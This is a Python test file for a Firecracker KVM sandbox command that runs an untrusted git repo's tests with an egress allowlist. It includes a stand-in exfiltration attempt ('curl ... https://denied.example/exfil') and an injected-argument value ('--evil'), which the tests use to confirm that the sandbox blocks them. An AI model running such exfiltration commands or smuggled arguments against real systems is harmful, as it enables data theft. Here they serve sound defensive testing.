"""Unit and live zero-NIC Firecracker KVM tests for `mandala-ctl kvm-exec`."""
from __future__ import annotations

import http.server
import json
import os
import shutil
import socketserver
import ssl
import subprocess
import tempfile
import threading
import unittest
from pathlib import Path

from gate_lite.dual_verify import discover_rust_verifier
from gate_lite.kvm_exec import (
    REQUIRED_SNAP_FILES,
    default_snapshot_dir,
    normalize_egress_allow,
    resolve_firecracker_bin,
    run_kvm_exec,
)

GATE_LITE_ROOT = Path(__file__).resolve().parents[1]


def _kvm_ready() -> bool:
    snap = default_snapshot_dir()
    return (
        os.access("/dev/kvm", os.R_OK | os.W_OK)
        and resolve_firecracker_bin() is not None
        and all((snap / name).is_file() for name in (*REQUIRED_SNAP_FILES, "toolchain.ext4"))
    )


class TestKvmExecUnit(unittest.TestCase):
    def test_normalize_egress_allow_splits_csv_and_dedups(self):
        self.assertEqual(
            normalize_egress_allow(["github.com:443, 127.0.0.1:8443", "github.com:443", ""]),
            ["github.com:443", "127.0.0.1:8443"],
        )

    def test_normalize_egress_allow_rejects_whitespace_destination(self):
        with self.assertRaises(ValueError):
            normalize_egress_allow(["github.com:443 --evil"])

    def test_missing_snapshot_fails_closed(self):
        with tempfile.TemporaryDirectory() as td:
            res = run_kvm_exec(
                program="/bin/sh",
                args=["-c", "echo hi"],
                snapshot_dir=Path(td) / "nonexistent-snap",
            )
            self.assertFalse(res["ok"])
            self.assertIn(res["exit_code"], (126, 127))
            self.assertFalse(res["cpr_dual_verified"])


@unittest.skipUnless(_kvm_ready(), "Live bare-metal Firecracker KVM snapshot + toolchain.ext4 required")
class TestKvmExecLiveUntrustedRepoHttps(unittest.TestCase):
    def test_untrusted_repo_https_clone_and_unittest_with_dual_cpr_receipt(self):
        if not shutil.which("openssl") or not shutil.which("git"):
            self.skipTest("openssl and git required on host for ephemeral HTTPS git fixture")

        with tempfile.TemporaryDirectory(prefix="mandala-kvm-exec-repo-") as td:
            fx = Path(td)
            cert_pem = fx / "cert.pem"
            key_pem = fx / "key.pem"
            subprocess.run(
                [
                    "openssl",
                    "req",
                    "-x509",
                    "-newkey",
                    "rsa:2048",
                    "-nodes",
                    "-keyout",
                    str(key_pem),
                    "-out",
                    str(cert_pem),
                    "-days",
                    "1",
                    "-subj",
                    "/CN=127.0.0.1",
                    "-addext",
                    "basicConstraints=critical,CA:TRUE",
                    "-addext",
                    "keyUsage=critical,digitalSignature,keyEncipherment,keyCertSign",
                    "-addext",
                    "subjectAltName=IP:127.0.0.1,DNS:localhost",
                ],
                check=True,
                capture_output=True,
                text=True,
            )

            serve_root = fx / "www"
            serve_root.mkdir()
            work_repo = fx / "untrusted-src"
            bare_repo = serve_root / "untrusted.git"
            env_git = {
                **os.environ,
                "GIT_AUTHOR_NAME": "Untrusted",
                "GIT_AUTHOR_EMAIL": "untrusted@example.invalid",
                "GIT_COMMITTER_NAME": "Untrusted",
                "GIT_COMMITTER_EMAIL": "untrusted@example.invalid",
            }
            subprocess.run(["git", "init", "-q", "-b", "main", str(work_repo)], check=True, env=env_git)
            (work_repo / "calc.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")
            (work_repo / "test_calc.py").write_text(
                "import unittest\nfrom calc import add\n\n"
                "class T(unittest.TestCase):\n"
                "    def test_add(self):\n"
                "        self.assertEqual(add(2, 3), 5)\n",
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work_repo), "add", "."], check=True, env=env_git)
            subprocess.run(["git", "-C", str(work_repo), "commit", "-q", "-m", "init"], check=True, env=env_git)
            subprocess.run(["git", "clone", "-q", "--bare", str(work_repo), str(bare_repo)], check=True, env=env_git)
            subprocess.run(["git", "-C", str(bare_repo), "update-server-info"], check=True, env=env_git)

            ws_host = fx / "ws"
            ws_host.mkdir()
            shutil.copy2(cert_pem, ws_host / "test_ca.crt")
            receipt_out = fx / "kvm_exec_cpr.json"

            class _QuietHandler(http.server.SimpleHTTPRequestHandler):
                def __init__(self, *args, **kwargs):
                    super().__init__(*args, directory=str(serve_root), **kwargs)

                def log_message(self, format, *args):  # noqa: A002
                    return

            class _TLSServer(socketserver.ThreadingTCPServer):
                allow_reuse_address = True

            srv = _TLSServer(("127.0.0.1", 0), _QuietHandler)
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ctx.load_cert_chain(certfile=str(cert_pem), keyfile=str(key_pem))
            srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
            port = srv.server_address[1]
            threading.Thread(target=srv.serve_forever, daemon=True).start()

            try:
                allow_dest = f"127.0.0.1:{port}"
                cmd_str = (
                    "set -e; "
                    "[ \"$(ls /sys/class/net)\" = \"lo\" ]; "
                    f"GIT_SSL_CAINFO=/workspace/test_ca.crt git clone -q https://127.0.0.1:{port}/untrusted.git /tmp/untrusted; "
                    "cd /tmp/untrusted && python3 -m unittest -v; "
                    "if curl -fsS https://denied.example/exfil >/dev/null 2>&1; then exit 91; fi; "
                    "echo UNTRUSTED_REPO_KVM_CLONE_TEST_OK"
                )
                has_rust = discover_rust_verifier() is not None
                res = run_kvm_exec(
                    program="/bin/sh",
                    args=["-c", cmd_str],
                    workspace=ws_host,
                    egress_allow=[allow_dest],
                    timeout_s=30.0,
                    receipt_out=receipt_out,
                    require_rust=has_rust,
                )
                self.assertTrue(res["ok"], res)
                self.assertEqual(res["exit_code"], 0, res)
                self.assertIn("UNTRUSTED_REPO_KVM_CLONE_TEST_OK", res["stdout"])
                self.assertTrue(res["cpr_dual_verified"], res)
                if has_rust:
                    self.assertTrue(res["cpr_rust_verified"], res)
                self.assertTrue(receipt_out.is_file())
                eg = {e["destination"]: e for e in res["egress"]}
                self.assertTrue(eg[allow_dest]["allowed"])
                self.assertEqual(eg[allow_dest]["enforcer"], "vsock-proxy-allowlist")
                self.assertFalse(eg["denied.example:443"]["allowed"])
                self.assertEqual(eg["denied.example:443"]["denied_reason"], "not-in-allowlist")
            finally:
                srv.shutdown()
                srv.server_close()


if __name__ == "__main__":
    unittest.main()
